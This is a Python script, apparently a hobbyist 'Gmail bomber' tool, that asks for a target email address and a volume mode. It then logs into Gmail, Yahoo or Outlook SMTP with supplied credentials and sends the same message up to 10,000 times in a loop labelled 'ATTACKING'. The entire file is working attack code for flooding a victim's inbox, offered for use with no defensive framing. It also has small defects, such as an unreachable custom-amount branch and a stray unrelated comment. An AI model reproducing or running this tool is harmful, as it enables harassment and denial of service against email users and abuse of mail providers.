#MAKIMG A GMAIL BOMER

import smtplib
import sys


class bcolors:
    GREEN = '\033[92m'
    YELLOW = '\033[93m'
    RED = '\033[91m'


def LOGO():
        print(bcolors.GREEN + "+[+[+[NGBOMER]+]+]+]")
        print(bcolors.GREEN + "+[+[+[+[MADE WITH CODES]+]+]+]")
        print(bcolors.RED + '''                                ############################################################
                                #                                                          #
                                #   ##    ##   ######      #######   #######   ######      #
                                #   ###   ##  ##          ##        ##        ##           #
                                #   ####  ##  ##   ####   ######    ######    ######       #
                                #   ## ## ##  ##     ##        ##        ##        ##      #
                                #   ##  ####  ##     ##        ##        ##        ##      #
                                #   ##   ###   #######   #######   #######   ######        #
                                #      author: settins                                     #
                                ############################################################
                                                                         ,-.--.                                
                                                                       ' (BOOM)
                                ________________________________________ ''')     
        
class Email_Bomber:
    count = 0

    def __init__(self):
        try:
            print(bcolors.RED + "\n[++[initializing NG BOMER ......]++]")
            self.target_email = input(bcolors.YELLOW + "\n[+] Enter Target Email: ")
            self.mode = int(input(bcolors.YELLOW + "[+] Enter Mode (1,2,3,4): || 1(1000) 2(500) 3(250) 4(10000) || : "))
            if int(self.mode) > 4 or int(self.mode) < 1:
                print(bcolors.RED + "\n[+] Invalid Mode Selected. Exiting...")
                sys.exit(1)
        except Exception as e:
            print(bcolors.RED + "\n[+] Error: " + str(e))
            sys.exit(1)        
    def bomb(self):
        try:
            print(bcolors.GREEN + "\n[+] Setting up bomb Email [+]") 
            self.amount = None
            if self.mode == int(1):
                self.amount = int(1000)
            elif self.mode == int(2):
                self.amount = int(500)
            elif self.mode == int(3):
                self.amount = int(250)
            elif self.mode == int(4):
                self.amount = int(10000)
            else:
                self.amount = int(input(bcolors.YELLOW + "\n[+] choose a custom amount: "))
                print(bcolors.GREEN + f"\n[+] you have selected BOMB mode: {self.mode} and {self.amount} emils [+]")
        except Exception as e:
            print(bcolors.RED + "\n[+] Error:  {e}")


    def email(self):
        try:
            print("\n[+]setting up email [+]")
            self.server = str(input(bcolors.YELLOW + "enter email server | or select premade options - 1:Gmail 2:Yahoo 3:Outlook <: "))
            premade = ['1', '2', '3']
            defult_port = True 
            if self.server not in premade:
                defult_port = False 
                self.port = int(input(bcolors.YELLOW + "Enter port number <: "))

            if defult_port == True:
                self.port = int(587)


            if self.server ==  "1":
                self.server = 'smtp.gmail.com'
            elif self.server == "2":
                self.server = "smtp.mail.yahoo.com"
            elif self.server == "3":
                self.server = "smtp-mail.outlook.com"

            self.fromAddr = str(input(bcolors.YELLOW + "Enter from address <: "))
            self.frompwd = str(input(bcolors.YELLOW + "Enter from password <: "))
            self.subject = str(input(bcolors.YELLOW + "Enter subject  <: "))
            self.message = str(input(bcolors.YELLOW + "Enter message <: "))

            # Build simple RFC-822 style message
            self.msg = f"From: {self.fromAddr}\nTo: {self.target_email}\nSubject: {self.subject}\n\n{self.message}\n"

            # create SMTP connection and authenticate
            self.s = smtplib.SMTP(self.server, self.port)
            self.s.ehlo()
            self.s.starttls()
            self.s.ehlo()
            self.s.login(self.fromAddr, self.frompwd)
        except Exception as e:
            print(f"ERROR: {e}")

    def send(self):
     try:
           # use the target email provided by the user
          self.s.sendmail(self.fromAddr, self.target_email, self.msg)
          self.count +=1
          print(bcolors.RED + f"BOMB: {self.count}")
     except Exception as e:
         print(f"ERROR: {e}")

    def attack(self):
      print(bcolors.RED + "\n [+] ATTACKING ....[+]")
      for _ in range(self.amount):
         try:
             self.send()
         except Exception:
             pass
      print(bcolors.RED + "\n [+]ATTACKING ..... FINISHED[+]")
      sys.exit(0)


# Provide a simple pure-Python implementation of a range-like class to satisfy

if __name__=='__main__':
    LOGO()
    bomb = Email_Bomber()
    bomb.bomb()
    bomb.email()
    bomb.attack()




   